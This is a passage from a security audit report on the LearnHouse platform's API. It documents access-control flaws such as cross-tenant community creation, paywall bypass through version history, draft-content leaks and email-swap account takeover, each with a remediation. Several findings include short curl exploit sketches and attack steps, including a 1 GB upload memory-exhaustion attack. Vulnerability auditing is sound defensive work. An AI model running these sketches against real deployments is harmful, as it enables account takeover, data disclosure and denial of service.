- **Potential vuln**: `apps/api/src/routers/analytics.py:304-350` gates only on `_verify_org_membership` (any member, **not** admin). The event body `FrontendEvent` (`:79-83`) exposes `properties: dict = {}` and `session_id: str` — **both fully attacker-controlled** — and only `event_name` (5-item whitelist `ALLOWED_FRONTEND_EVENTS`) and `seconds_spent` (capped) are constrained. `user_id` is safely forced to the caller (`:344`), but the untouched property fields (`course_uuid`, `activity_uuid`, `activity_type`, `path`, `query`, `results_count`, `device_type`, `referrer_domain`, `country_code`) are exactly what the org-admin dashboards aggregate (`services/analytics/queries.py` `TOP_COURSES`, `ACTIVITY_ENGAGEMENT`, `VISITORS_BY_*`, `SEARCH_EFFECTIVENESS`). `country_code` is written with `setdefault` (`analytics.py:338-339`), so a client-supplied `x-country-code` header (`:335`) wins over the proxy's value → geo spoofable. Result: any member (incl. lowest-priv student) injects unlimited whitelisted events with forged dimensions, corrupting every org-admin metric (inflated counts, fake courses/activities/countries/referrers/search terms). Secondary: enabling analytics ships per-user behavioral history (path, device, country, search queries, time-on-activity) to the external Tinybird service — a new privacy/data-egress surface (admin-scoped on read, but the data now lives off-box). **Not** SQLi (properties are `json.dumps`'d into one column and read via typed `JSONExtract*`) and **not** SSRF (Tinybird host/token are server-config only) — verified.
- **Who can trigger**: **any authenticated org member** (role 4).
- **Exploit sketch**: org sets `LEARNHOUSE_TINYBIRD_API_URL`. A student loops `POST /api/v1/analytics/events {"event_name":"course_view","org_id":<own>,"properties":{"course_uuid":"<rival_course>","country_code":"US","referrer_domain":"competitor.example"}}` → the admin "Top Courses / Visitors by Country / Referrers" dashboards now report attacker-chosen values.
- **Remediation**: validate/whitelist `properties` keys and value shapes (or bind them server-side from the referenced resources); ignore client `country_code` when a trusted proxy header is present; consider server-side sampling/aggregation rather than trusting client event bodies.

---

### F-47 — [Low/Medium] Podcasts: the feature toggle is enforced on only 4 of 17 endpoints (episode CRUD/upload/mutation stays live when "disabled") + 1 GB in-RAM audio-upload DoS

- **Flag**: `podcasts` — v1 `podcasts.enabled=False` (`db/organization_config.py:78`), v2 `admin_toggles.podcasts.disabled` (`:181`). Enforced only inside the service via `_is_podcasts_feature_enabled` (`apps/api/src/services/podcasts/podcasts.py:44-55`) — there is **no** router-level dependency (`router.py:239-248`).
- **What it enables**: podcast + episode CRUD, audio/thumbnail upload, and public podcast/episode reads under `/api/v1/podcasts/*`.
- **New attack surface / gap**: the enabled-gate is called on only **4** of 17 endpoints — `get_podcast` (`:139`), `get_podcast_meta` (`:215`), `get_podcasts_orgslug` (`:283`), and `create_podcast` via `check_limits_with_usage` (`:481`). **Ungated:** `update_podcast`, `delete_podcast`, `update_podcast_thumbnail`, `get_podcast_user_rights`, and the **entire episode surface** — list, `create_episode`, `reorder_episodes`, `get_episode`, `update_episode`, `delete_episode`, `upload_episode_audio_file`, `upload_episode_thumbnail_file`. `create_episode` uses the **wrong gate** entirely: `check_feature_access("podcasts")` (`services/podcasts/episodes.py:198`) only checks the **plan tier** (`security/features_utils/usage.py:454-507`), never `resolved["enabled"]`.
- **Potential vuln**:
  - **The "disabled" feature can't actually be turned off.** With `podcasts.enabled=False`, an org still serves and mutates episode data: `GET /podcasts/{uuid}/episodes` (RBAC-READ but no feature gate) → enumerate `episode_uuid`s → `GET /podcasts/episodes/{uuid}` (no gate) returns full episode content/audio; authors can still create/update/delete episodes and upload media. So the whole attack surface of a nominally-off feature stays exposed.
  - **1 GB in-memory audio-upload DoS.** Episode audio upload (`services/podcasts/thumbnails.py` → `services/utils/upload_content.py:upload_file`) validates via `apps/api/src/security/file_validation.py`, where `audio.max_size = 1 * _GB` (`:212`) and `validate_upload` returns the **whole file as one `bytes`** (`:399`) held through `upload_content`. nginx permits 6 GB bodies (F-20). Any user with episode create/update rights — a **CONTRIBUTOR**-level author (`security/rbac/resource_access.py:771-782` accepts CONTRIBUTOR for write) — can push ~1 GB per request into shared-worker RAM; a few concurrent uploads OOM the worker. (Audio magic-byte validation is also weak — 2-byte MPEG sync words / RIFF/OggS/`ftyp` are polyglot-friendly, `file_validation.py:67-90` — though the stored file gets a server-chosen extension and is served as a download, so this is a robustness note, not a stored-XSS.)
  - **Latent (not live) SEO-dict sink.** `PodcastUpdate.seo` is an **unvalidated arbitrary `dict`** (`db/podcasts/podcasts.py:73`), stored raw (`services/podcasts/podcasts.py:688-692`) and returned raw in `PodcastRead.seo` — the declared `PodcastSEO` schema is bypassed. The known renderers are safe today (JSON-LD is `\u00xx`-escaped in `apps/web/components/SEO/JsonLd.tsx`; React escapes meta-tag attribute values), so this is a **latent** injection sink, flagged for the frontend, not a confirmed XSS.
- **Who can trigger**: for the DoS, any user with episode create/update rights (contributor-level author, non-admin); for the toggle-gap disclosure, any course/podcast reader (incl. anonymous on a public+published podcast).
- **Exploit sketch**: org "disables" podcasts believing the surface is gone; a contributor still `PUT /api/v1/podcasts/episodes/{uuid}/audio` with a 1 GB polyglot audio file, repeated concurrently → worker OOM; meanwhile any member reads existing episodes via the ungated by-uuid endpoints.
- **Remediation**: apply `_is_podcasts_feature_enabled` (or a router-level `require_podcasts_feature`, mirroring boards/playgrounds) to **all** podcast/episode routes; replace `create_episode`'s `check_feature_access` with the enabled-gate; stream-validate audio with a hard byte cap instead of buffering 1 GB; enforce the `PodcastSEO` schema instead of accepting an arbitrary dict.

---

### F-48 — [Low, AI-gated] Boards/Playgrounds feature gates **fail open** on body-parameter AI routes → `boards.enabled`/`playgrounds.enabled` unenforced on the generation endpoints

- **Flag**: `boards` / `playgrounds` admin toggles (as F-45/F-47).
- **What it enables**: board & playground AI generation — `POST /boards/playground/{start,iterate}`, `GET /boards/playground/session/{uuid}`, `POST /playgrounds/generate/{start,iterate}`, `GET /playgrounds/generate/session/{uuid}`.
- **New attack surface / gap**:
  - `require_boards_feature` (`apps/api/src/security/features_utils/dependencies.py:318-319`) and `require_playgrounds_feature` (`:375-376`) both `return True` (**fail open**) when they cannot resolve an `org_id` from the **path or query**. The generation routes carry their `playground_uuid` / `board_uuid` in the **request body / session** (`apps/api/src/schemas/playgrounds_generator.py:12-22`; `schemas/boards_playground.py:5-14`), so the gate never calls `_check_feature_enabled` — `playgrounds.enabled` is not enforced on `/playgrounds/generate/*` even though the router declares the dep (`routers/playgrounds/playgrounds_generator.py:31`).
  - The **boards playground router has no feature dependency at all** — `router = APIRouter()` (`routers/boards/boards_playground.py:32`), mounted with only `require_authenticated_user` + `require_plan_for_boards` (plan, not flag) at `router.py:326-331`. So `/boards/playground/*` runs regardless of `boards.enabled`.
  - Related authz gap (F-E from the sub-audit): the boards AI session checks only `is_org_member` (`routers/boards/boards_playground.py:84-96,171-183`), **not** access to the specific `board_uuid` — any org member can bind an AI session to a private board and spend org AI credits (`reserve_ai_credit(..., amount=3)`), cross-member credit/compute abuse (prompt context is client-supplied, so no content leak).
- **Potential vuln**: a "disabled" boards/playgrounds feature's AI-generation surface remains reachable, letting any authenticated org member drive LLM generation and drain org AI credits in an org where an admin turned the feature off. **AI-gated** — only bites when the AI integration (F-06 cluster) is also enabled, so runtime impact is credit/compute abuse, not data disclosure.
- **Who can trigger**: any authenticated org member.
- **Remediation**: make `require_*_feature` **fail closed** (resolve org_id from the body/session, or reject when it cannot be resolved on these routes); add `require_boards_feature` to the boards-playground router; add a per-board access check to the boards AI session handlers.

---

### Enablement cross-references (existing findings that are gated on a disabled feature — not re-reported)

These stage-01/02 findings are **already logged**; recorded here only to make the "disabled feature → attacker" relationship explicit for this stage:

- **AI integration** (`is_ai_enabled=false`, `LEARNHOUSE_IS_AI_ENABLED`) is the disabled feature whose enablement activates: **F-06** (caption-code path traversal → arbitrary file write), **F-07** (RAG chat bypasses per-course read authz), **F-08** (scenario generation grounds without authz), **F-26** (playground generator injects RAG content w/o course READ), **F-27** (activity AI-chat history by client-supplied uuid), **F-33** (course-planning forwards attacker URLs to the LLM provider). All marked `[AI-gated]` in stage-01/02.
- **Boards** (per-org toggle) is the disabled feature gating: **F-11** (collab VIEWERs get WRITE), **F-20** (unbounded Yjs doc size DoS), **F-22** (collab rate-limit blindness), **F-30** (collab `boardUuid` path interpolation) — plus new **F-45**/**F-48** above.
- **Playgrounds** (per-org toggle) gates **F-26** — plus new **F-48** above.

### Checked this stage and found hardened / not a disabled-feature vuln (so later stages don't re-chase)

- **HLS adaptive streaming** (`LEARNHOUSE_HLS_ENABLED`, off by default). Enabling activates `/api/v1/stream/hls/*` and `/stream/block-hls/*` — but both call `_verify_course_activity_access` (RBAC READ) **before** reading any asset, validate the client sub-path with `_safe_hls_relpath` (rejects traversal/NUL/absolute), and serve the AES-128 `.key` **only** through the authed, never-cached, never-redirected path (`apps/api/src/routers/stream.py:309-386,403-440`). ffmpeg transcode uses arg-list form on server-generated `content/…` paths (corroborates stage-01/02). No new sink.
- **Playground `html_content`** (playgrounds feature). Stored verbatim (`db/playgrounds.py:20-22`) and served raw in JSON, but the frontend renders it **only** through a sandboxed iframe: `apps/web/components/Playground/PlaygroundPreview.tsx:28,105` sets `iframe.srcdoc` with `sandbox="allow-scripts"` and **no `allow-same-origin`** (opaque origin) — script runs but cannot touch the LearnHouse origin/cookies/tokens. No `dangerouslySetInnerHTML` render path exists for playground content (whole-app grep: only `JsonLd.tsx`, boards `EmbedBlockComponent.tsx`, `EmbedObjects/EmbedObjectsComponent.tsx`). XSS-contained.
- **Boards / course-editor "content embedding"** (`EmbedBlockComponent.tsx`, `EmbedObjectsComponent.tsx`). Embed code is DOMPurify-sanitized with a restrictive allowlist (`ADD_TAGS:['iframe']`, `ALLOWED_ATTR` excludes all event handlers and `srcdoc`; DOMPurify strips `javascript:` URIs), and iframes carry a `sandbox`. `JsonLd.tsx` escapes `<`/`>`/`&` to `\u00xx`, blocking `</script>` breakout. No stored XSS via these sinks.
- **Custom domains** (`custom_domain=false`, off by default). Verification is admin-triggered and admin-controlled; DNS TXT + SSL checks route the destination through the SSRF guard `resolve_and_validate_url` (`services/orgs/custom_domains.py:594`) before connecting. F-40 already covers the non-admin verification-token read asymmetry; no additional attacker-reachable SSRF found (the actor is the org admin who owns the domain).
- **Analytics / audit SQL** (Tinybird enabled). All interpolated values are int-cast (`org_id`, `days`, per-user `user_id`) or regex-validated (`course_uuid` `^[a-zA-Z0-9_-]+$`, len≤100) before `.format()`; attacker `properties` reach SQL only via typed `JSONExtract*`, never string concat. No injection (corroborates stage-01's CSV/analytics notes). Latent: an `org_id=0` "all-orgs" sentinel exists but requires a `UserOrganization` row for org 0 (unreachable with autoincrement ids ≥1).
- **Payments / SCORM / SSO / audit_logs / advanced-analytics** — `EE_ONLY_FEATURES` (`apps/api/src/core/deployment_mode.py:24-27`), **absent** in this OSS checkout (`mode:"oss"`); their code is not present to audit. Out of scope per stage-00.
- **Assignments toggle is dead** (always-on) — see the defaults nuance above; not a new vuln, but it means the assignment surface is unconditionally reachable regardless of `AssignmentOrgConfig.enabled`.

---

## API vulnerabilities

> Stage: **04 — API vulnerabilities & channel consistency** (this session). Append-only; extends stages 00–03. Methodology: rebuilt the full `/api/v1` endpoint inventory from `apps/api/src/router.py` (router-level deps) + every `routers/**` file, then for each write/read path checked auth, per-resource authorization (is `check_resource_access` called with the *correct* `AccessAction`?), mass-assignment surface, response filtering, rate limits, and — the stage's focus — **channel consistency**: the Next.js `apps/web` UI gates vs. FastAPI enforcement, and list-endpoint filtering vs. the direct by-id/by-uuid reads. Five parallel sub-audits (courses/chapters/activities; users/roles/usergroups; discussions/communities; assignments; a frontend gate→endpoint map) located candidates; **every `file:line` recorded below was independently re-read in source by this session before it was written.** New IDs continue from stage-03 (F-48).
>
> Net-new confirmed this stage: **F-49** (cross-tenant community create/read via an unresolvable RBAC element string), **F-50** (activity version-history endpoints bypass paywall + usergroup-lock + draft gating — anonymous-reachable), **F-51** (chapter-by-id draft-activity content leak), **F-52** (Maintainer email-swap ATO via the session `/users` route), **F-53** (any org member can create usergroups), **F-54** (a course *contributor* can publish/unpublish a course), plus lower-severity **F-55…F-60**. The remainder of the API surface strongly corroborated the "heavily hardened" verdict — see *Verified hardened this stage*.
>
> **Reachability note:** this is a **single-tenant** deployment (`multi_org_enabled:false`, one org `default`). The cross-tenant half of **F-49** is therefore latent here exactly as F-14 (multi-tenant CORS) and F-36 are — the code defect is real and in scope, but not exercisable until a second org exists. All other findings are reachable as-deployed.

---

### F-49 — [High, multi-tenant] Cross-tenant community create & private-community disclosure: RBAC element string `community_{org.org_uuid}` never resolves, collapsing org-scoping

- **Method + path**: `POST /api/v1/communities/?org_id=<VICTIM_ORG_ID>` (org_id is a **query** param); and `GET /api/v1/communities/org/{org_id}/page/{page}/limit/{limit}`
- **Handler**: `apps/api/src/routers/communities/communities.py:49` (`api_create_community`) → `apps/api/src/services/communities/communities.py:30` (`create_community`); read: `.../communities.py:119` → `services/communities/communities.py:104` (`get_communities_by_org`).
- **Auth required**: yes (rejects anonymous — `authorization_verify_if_user_is_anon`, `communities.py:43`).
- **Authorization check**: **insufficient** — the role check is not scoped to the target org because the element UUID it is given can never resolve to a real resource.
- **Vulnerability class**: cross-tenant broken access control / BOLA on `org_id` (OWASP API1/API5).
- **Channel divergence**: the UI mounts community management behind org-admin (`isAdmin`) + the `communities` feature flag and only ever passes the *current* org; the API accepts an arbitrary `org_id` query param and never checks the caller is a member/admin of it.
- **Evidence** — the sink writes the attacker-chosen org with no membership check, gated only by a broken role check:
  ```python
  # services/communities/communities.py
  53  has_create_permission = await authorization_verify_based_on_roles(
  54      request, current_user.id, "create", f"community_{org.org_uuid}", db_session)  # ← "community_org_<uuid4>"
  ...
  64  community = Community(name=..., org_id=org_id, community_uuid=f"community_{uuid4()}", ...)  # :68 org_id = query param
  ```
  Trace of why the org-scoping fails: `org.org_uuid` is `f"org_{uuid4()}"` (`services/orgs/orgs.py:280`), so the element string is `community_org_<uuid4>`. `check_element_type` classes it "community" (`security/rbac/utils.py:31`) and `get_element_organization_id` looks it up as `Community.community_uuid == "community_org_<uuid4>"` (`utils.py:173-174`) — but real communities are `community_<uuid4>`, so it **returns None**. In `authorization_verify_based_on_roles` (`rbac.py:356`) `target_org_id` is then `None`, so `_load_applicable_roles(..., None)` takes the unscoped branch and returns *every* role the caller holds in *any* org plus global roles (`rbac.py:248-258`). The seeded global **Admin**/**Maintainer** roles (`org_id=NULL`) both set `communities.action_create=True` (`services/setup/setup.py:101-102, 221-222`), so any admin/maintainer of *any* org passes. The router even guards cross-tenant *course* linkage (`routers/communities/communities.py:63-80`) but never the caller's org membership. The read path (`get_communities_by_org`) has the identical broken operand (`services/communities/communities.py:156-157`) → an admin/maintainer of any org receives **all** communities of the queried org, including `public=False` ones (`:166`).
- **Exploit sketch**:
  ```
  curl -X POST 'https://TARGET/api/v1/communities/?org_id=<VICTIM_ORG>' \
       -H 'Cookie: LH_access=<attacker session — admin/maintainer in ANY org>' \
       -H 'Content-Type: application/json' \
       -d '{"name":"Rogue","description":"x","public":true}'
  # then GET /api/v1/communities/org/<VICTIM_ORG>/page/1/limit/50  → lists victim's private communities
  ```
- **Impact**: In a multi-org / SaaS deployment: plant public communities (spam / content injection — a public community then lets any authenticated user post discussions/comments) inside another tenant, and enumerate another tenant's private community inventory (`name`, `description`, `moderation_words`, `moderation_settings`, course linkage). This is the exact cross-org escalation the `rbac.py:352-356` comment claims to prevent. **This is the only place in the codebase that double-prefixes an org uuid into an element string** (whole-`services/` grep: only `communities.py:54,157`); every other subsystem passes `org.org_uuid` directly and resolves correctly. Not reachable in this single-tenant deployment (needs ≥2 orgs), so High **only** under multi-org.
- **Remediation**: pass a resolvable element (the org's own `org_uuid`, or add an explicit `require_org_admin(acting_user_id, org_id, ...)`), matching the orgs router's own `rbac_check(request, org.org_uuid, ...)` pattern. Fixing both `communities.py:54` and `:157` closes create and read.

---

### F-50 — [High] Activity version-history endpoints bypass the paywall, the usergroup lock **and** the draft gate (full + historical content to anonymous)

- **Method + path**: `GET /api/v1/activities/{activity_uuid}/versions` and `GET /api/v1/activities/{activity_uuid}/versions/{version_number}`
- **Handler**: `apps/api/src/routers/courses/activities/activities.py:134` / `:166` → `apps/api/src/services/courses/activities/versioning.py:84` (`get_activity_versions`) / `:150` (`get_activity_version`).
- **Auth required**: no — `Depends(get_current_user)` admits `AnonymousUser`; the activities router carries no router-level dependency.
- **Authorization check**: **insufficient** — course-level `READ` only; the per-activity entitlement/lock/publish gates are omitted.
- **Vulnerability class**: broken access control — paywall + cohort-lock + draft bypass (same family as **F-04** / **F-28**, distinct code path).
- **Channel divergence**: the correct single-activity read `get_activity` strips restricted content; the version-history read (a *separate* handler) does not, and additionally exposes **prior revisions** the current-state read never would.
- **Evidence**:
  ```python
  # services/courses/activities/versioning.py  (get_activity_versions; get_activity_version is identical)
  119  await check_resource_access(request, db_session, current_user, course.course_uuid, AccessAction.READ)
  ...
  139  content=version.content,   # returned verbatim — no paid-access / lock / published gating
  ```
  The reference path `get_activity` (`services/courses/activities/activities.py:143-155`) applies `check_ee_activity_paid_access` (blanks `content`→`{"paid_access":False}`) **and** `_apply_activity_lock` (blanks locked `content`/`details`); neither is called in `versioning.py`, and there is no `Activity.published` filter. Anonymous gets course `READ` on a `public AND published` course (`security/rbac/resource_access.py:194-203`), and the course structure exposes the `activity_uuid` of restricted-but-published activities (`services/courses/chapters.py:339`), so the uuids needed are handed to the attacker.
- **Exploit sketch**: `curl 'https://TARGET/api/v1/activities/<restricted_or_paid_activity_uuid>/versions'` → full activity body (and every retained snapshot, up to `MAX_ACTIVITY_VERSIONS=20`) for a usergroup-locked / EE-paywalled activity the caller has no entitlement to. Reachable in OSS mode (`check_feature_access("versioning")` passes on any plan in OSS).
- **Impact**: premium/paywall bypass, cohort/usergroup restriction bypass, and disclosure of historical (including once-draft) content — reachable by anonymous visitors on public courses. Severity High (matches F-04).
- **Remediation**: route both version-read handlers through the same `check_ee_activity_paid_access` + `_apply_activity_lock` (+ non-editor `published` gate) as `get_activity`, or restrict version history to callers with course `UPDATE`.

---

### F-51 — [Medium] `GET /chapters/{chapter_id}` returns draft (unpublished) activities with full content (enumerable integer id)

- **Method + path**: `GET /api/v1/chapters/{chapter_id}` (`chapter_id` is a **sequential integer** → enumerable)
- **Handler**: `apps/api/src/routers/courses/chapters.py:67` (`api_get_coursechapter`) → `apps/api/src/services/courses/chapters.py:95` (`get_chapter`).
- **Auth required**: no — `Depends(get_current_user)` admits anonymous.
- **Authorization check**: present (course `READ`) but **no `published` filtering** for non-editors.
- **Vulnerability class**: unreleased-content disclosure (F-04 / F-28 family, distinct endpoint) + enumerable-id BOLA flavor.
- **Channel divergence**: every sibling listing filters drafts — `get_course_chapters` applies `Activity.published == True` for non-editors (`chapters.py:299-300, 354-355`) and even blanks `content` in its list projection (`:336`); `get_chapter` does neither.
- **Evidence**:
  ```python
  # services/courses/chapters.py  (get_chapter)
  122  await check_resource_access(request, db_session, current_user, course.course_uuid, AccessAction.READ)
  125  statement = (select(Activity).join(ChapterActivity, ...)
  128      .where(ChapterActivity.chapter_id == chapter_id))   # ← no Activity.published == True
  136  activities=[ActivityRead(**activity.model_dump()) for activity in activities]  # full content
  139  await _apply_locks_to_chapters([chapter], course, current_user, db_session)     # strips LOCKED only, not drafts
  ```
  `_apply_locks_to_chapters` (`chapters.py:378-457`) blanks `content` only for `lock_type == "restricted"` items (`:454-456`); a draft (`published=False`, default `lock_type="public"`) is returned in full.
- **Exploit sketch**: `for id in 1..N: curl 'https://TARGET/api/v1/chapters/'$id` → for any readable course (anonymous on public+published), returns every draft activity's `name` / `content` / `details` in one call.
- **Impact**: within-course disclosure of unpublished/draft activity content, enumerable by integer id. Severity Medium (bounded to courses the caller can READ; cross-org isolation holds).
- **Remediation**: filter `Activity.published == True` for non-editors in `get_chapter` (mirroring `get_course_chapters`), and route content through the paid/lock stripping.

---

### F-52 — [Medium] `PUT /users/{user_id}` lets a **Maintainer** change a co-member's email → account takeover (email-swap ATO via the session route)

- **Method + path**: `PUT /api/v1/users/{user_id}`
- **Handler**: `apps/api/src/routers/users.py:390` (`api_update_user`) → `apps/api/src/services/users/users.py:521` (`update_user`).
- **Auth required**: yes (session; router rejects API tokens).
- **Authorization check**: present but **over-broad** — `rbac_check("update", user.user_uuid)` is satisfied by the caller's `users.action_update` right (default **Maintainer** = role 2 has it, `services/setup/setup.py:164`), scoped only to *shared* orgs — with **no target-privilege guard**.
- **Vulnerability class**: BOLA (horizontal→vertical) / account-integrity — the same **email-swap ATO primitive as F-02**, reached through a different channel (session `/users` vs API-token `/admin`) and a lower privilege bar (Maintainer).
- **Channel divergence / relation to prior findings**: F-02 exploited the `/admin/*` API-token path *because it skips email re-verification*. This session path **does** reset `email_verified` on change (`users.py:586-589`) — but that does not prevent takeover: because the attacker *controls the new address*, they simply complete verification/reset there. Distinct from F-01 (role-assignment privesc) in mechanism.
- **Evidence**:
  ```python
  # services/users/users.py  (update_user)
  539  await rbac_check(request, current_user, "update", user.user_uuid, db_session)   # Maintainer passes
  580  user_data = user_object.model_dump(exclude_unset=True)   # UserUpdate exposes `email`
  587  if incoming_email is not None and incoming_email != user.email:
  588      user.email_verified = False   # forced re-verify, but attacker owns the new address
  591  for key, value in user_data.items():
  592      if key not in _PROTECTED_FIELDS:   # email is NOT protected
  593          setattr(user, key, value)
  ```
- **Exploit sketch**: as a Maintainer sharing an org with a victim (incl. an org **Admin**, or a **superadmin** who is a member), `PUT /api/v1/users/<victim_id>` `{"email":"attacker@evil.com"}` → request password reset / magic-login for `attacker@evil.com` → reset → log in as the victim.
- **Impact**: co-member account takeover (up to org-Admin / member-superadmin) from the Maintainer tier — governance collapse in the same direction as F-01/F-02, via a distinct endpoint. Severity Medium (Maintainer precondition; heavily overlaps F-01/F-02's root causes).
- **Remediation**: add a target-privilege guard analogous to `_check_token_can_impersonate` (refuse editing a superadmin / higher-or-equal-role target) and restrict cross-account `email`/`username` changes to org admins; consider requiring re-auth for email change.

---

### F-53 — [Low/Med] `POST /usergroups/` grants **any org member** (missing `usergroups.action_create`)

- **Method + path**: `POST /api/v1/usergroups/` (body `UserGroupCreate` carries `org_id`)
- **Handler**: `apps/api/src/routers/usergroups.py:39` → `apps/api/src/services/users/usergroups.py:112` (`create_usergroup`).
- **Auth required**: yes (session or API token).
- **Authorization check**: **missing the function-level right** — only org *membership* is enforced; the `usergroups.action_create` permission is never consulted.
- **Vulnerability class**: broken function-level authorization (BFLA) / channel divergence.
- **Channel divergence**: the endpoint's own docstring says *"Requires admin/maintainer permissions on the organization"* and advertises `403`; the UI gates group management behind admin + the `usergroups` feature; the default **User** role is seeded `usergroups.action_create=False` — all bypassed.
- **Evidence**:
  ```python
  # services/users/usergroups.py  (create_usergroup)
  137  await require_org_membership(resolve_acting_user_id(current_user), usergroup_create.org_id, db_session)
  142  await rbac_check(request, usergroup_uuid="usergroup_X", current_user=current_user, action="create", db_session=db_session)  # org_id defaulted to None
  ```
  With `org_id=None`, `rbac_check` takes its else-branch (`usergroups.py:784`) → `authorization_verify_based_on_roles_and_authorship(..., "create", ...)`, and for `action=="create"` the author check returns `True` unconditionally (`security/rbac/rbac.py:203-204`) → granted at `rbac.py:492-494`. The sibling `create_role` does the check correctly with `require_org_role_permission(..., "roles", "action_create")` (`services/roles/roles.py:58`).
- **Exploit sketch**: as a plain learner (role 4, member of the org), `POST /api/v1/usergroups/` `{"name":"x","org_id":<own_org>}` → `200`, group created.
- **Impact**: **bounded** — the learner cannot *populate* the group (`add_users` / `add_resources` re-check the right via the org-scoped path, `usergroups.py:488-495, 637-644`) — so the net effect is orphan empty usergroups (plan-quota abuse, clutter) plus a broken-authorization contract. Severity Low/Medium.
- **Remediation**: pass `org_id=usergroup_create.org_id` into `rbac_check` (hitting the `require_org_role_permission(..., "usergroups", "action_create")` branch), mirroring `create_role`.

---

### F-54 — [Low/Med] `PUT /courses/{course_uuid}`: a course **CONTRIBUTOR** can publish/unpublish (sensitive-field gate omits `published`)

- **Method + path**: `PUT /api/v1/courses/{course_uuid}` with `{"published": true|false}`
- **Handler**: `apps/api/src/routers/courses/courses.py:576` → `apps/api/src/services/courses/courses.py:792` (`update_course`).
- **Auth required**: yes.
- **Authorization check**: `check_resource_access(UPDATE)` (passes for an ACTIVE **CONTRIBUTOR** — `security/rbac/resource_access.py:771-782`), plus an owner/admin-only gate that covers **only** `public` and `open_to_contributors`.
- **Vulnerability class**: channel divergence / privilege-boundary inconsistency (mass-assignment of a visibility field).
- **Evidence**:
  ```python
  # services/courses/courses.py  (update_course)
  823  if course_object.public is not None: sensitive_fields_updated.append("public")
  826  if course_object.open_to_contributors is not None: sensitive_fields_updated.append("open_to_contributors")
  857  if not (is_course_owner or is_admin_or_maintainer): raise HTTPException(403, ...)  # CREATOR/MAINTAINER/admin only
  867  for var, value in vars(course_object).items():
  868      if value is not None: setattr(course, var, value)   # `published` applied here — never gated
  ```
  `CourseUpdate` exposes `published` (`db/courses/courses.py`); it is absent from the sensitive-field list, so the owner-only gate (which explicitly excludes CONTRIBUTOR — the product's stated `manage_access` boundary) never runs for it.
- **Channel divergence**: the dashboard exposes publish/unpublish only to course owners/admins; the API lets any UPDATE-capable contributor toggle it. (`public` — which alone controls anonymous visibility — *is* correctly gated, so a contributor cannot make a private course anonymous; the impact is confined to the publish lifecycle.)
- **Exploit sketch**: as an ACTIVE contributor on a course, `PUT /api/v1/courses/{uuid}` `{"published": false}` → unpublishes a live course (learners lose access — sabotage), or `{"published": true}` prematurely releases a draft.
- **Impact**: availability/integrity of the course publish state by a non-owner contributor. Severity Low/Medium. (Related F-D observation from the sub-audit: chapter/activity `lock_type` and usergroup-lock management are likewise CONTRIBUTOR-reachable at `UPDATE` — but `lock_usergroups.py`'s docstring states that is intentional, so it is a consistency note, not scored here.)
- **Remediation**: add `published` to `sensitive_fields_updated` so it requires CREATOR/MAINTAINER/admin like `public`.

---

### F-55 — [Low] Cross-org usergroup lock: `_load_usergroup` resolves a usergroup UUID globally (no org filter)

- **Method + path**: `POST /api/v1/activities/{activity_uuid}/usergroups/{usergroup_uuid}` (and the chapter analogue)
- **Handler**: `apps/api/src/services/courses/lock_usergroups.py:50` (`_load_usergroup`) → `:59` (`_attach_usergroup`).
- **Auth required**: yes (course `UPDATE`).
- **Authorization check**: present for the *resource* (course UPDATE) but **missing a tenant check on the usergroup**.
- **Vulnerability class**: missing tenant validation / cross-org association.
- **Evidence**:
  ```python
  50  async def _load_usergroup(usergroup_uuid, db_session):
  52      ug = (await db_session.execute(select(UserGroup).where(UserGroup.usergroup_uuid == usergroup_uuid))).scalars().first()  # no org filter
  ...
  70  ugr = UserGroupResource(usergroup_id=usergroup_id, resource_uuid=resource_uuid, org_id=org_id, ...)  # org_id = course.org_id
  ```
- **Impact**: a course owner/contributor in org A who knows org B's (random) usergroup UUID can attach it to their restricted content, so org B group members satisfy the restricted-lock check for org A content. Bounded by the random-UUID barrier and needing a co-readable course. Severity Low; multi-org only.
- **Remediation**: require `UserGroup.org_id == course.org_id` in `_load_usergroup` (contrast the strict org-boundary enforcement for API tokens, `resource_access.py:589-596`).

---

### F-56 — [Low] API tokens bypass their own `rights` on discussion moderation (pin/lock/update/delete)

- **Method + path**: `PUT /api/v1/discussions/{uuid}/pin`, `.../lock`, `PUT/DELETE /api/v1/discussions/{uuid}`
- **Handler**: `apps/api/src/services/communities/discussions.py:373, 471, 540, 608` (moderation services).
- **Auth required**: yes; the discussions router admits API tokens (no `get_non_api_token_user`).
- **Authorization check**: present but **token-rights-blind** — each resolves `acting_user_id = resolve_acting_user_id(current_user)` and authorizes as the token's *creator*, never consulting the token's `rights` bucket.
- **Vulnerability class**: token-scope bypass — same class as **F-13** (admin API) and **F-37** (Zapier), distinct router.
- **Evidence**: `acting_user_id = resolve_acting_user_id(current_user)` at `discussions.py:373` (and 471/540/608) → the token acts with its admin creator's full authority; there is no `authorization_verify_api_token_permissions` call. (Contrast create-discussion/comment/vote, which use `current_user.id` — `0` for tokens — and thus block them.)
- **Impact**: a deliberately read-only-scoped org API token (creator = admin) can edit/delete/pin/lock discussions. Severity Low (needs a valid org token; same remediation family as F-13/F-37).
- **Remediation**: enforce the token's `rights` (and org boundary) on the moderation paths, or block API tokens from discussion moderation.

---

### Lower-severity / extension findings (verified, condensed)

| ID | Sev | Finding | Location |
|----|-----|---------|----------|
| F-57 | Low | **Draft assignment task content** (exam prompts) served by the by-uuid task reads — `Assignment.published` is consulted **only** in the list endpoint (`get_assignments_from_course`, `:4209`), not in `read_assignment_tasks`/`read_assignment_task` (answer keys *are* stripped). Extends **F-28** to the tasks endpoints; reachable via a published activity holding a draft assignment. | `services/courses/activities/assignments.py:1571, 1628` vs `:4209` |
| F-58 | Low | `update_user` persists unvalidated `details` (arbitrary dict) and `avatar_image` (arbitrary string) — the `setattr` loop only excludes `_PROTECTED_FIELDS`, and `_reject_urls_in_profile_fields` covers only display-name fields. `avatar_image` here bypasses the image-upload validation of the dedicated `/avatar` route. Extends **F-34** (which named only `profile`) with a wider sink set; stored-content risk depends on the frontend renderer. | `services/users/users.py:566-593` |
| F-59 | Low | `GET /discussions/{uuid}/reactions` returns every reactor's `user_uuid`/`username`/`first_name`/`last_name`/`avatar_image`; gated only by community `READ`, which is granted to **anonymous** on a `public` community → reactor-identity enumeration (no email). | `services/communities/reactions.py:20-77` |
| F-60 | Low | Reaction `emoji` is stored raw (`String(50)`, no whitelist) and returned verbatim → reaction-spam (unbounded distinct "emoji" rows per user) and a latent stored-XSS sink if the frontend renders it unescaped (F-29 "raw content" family, distinct field). | `services/communities/reactions.py:170-177` |

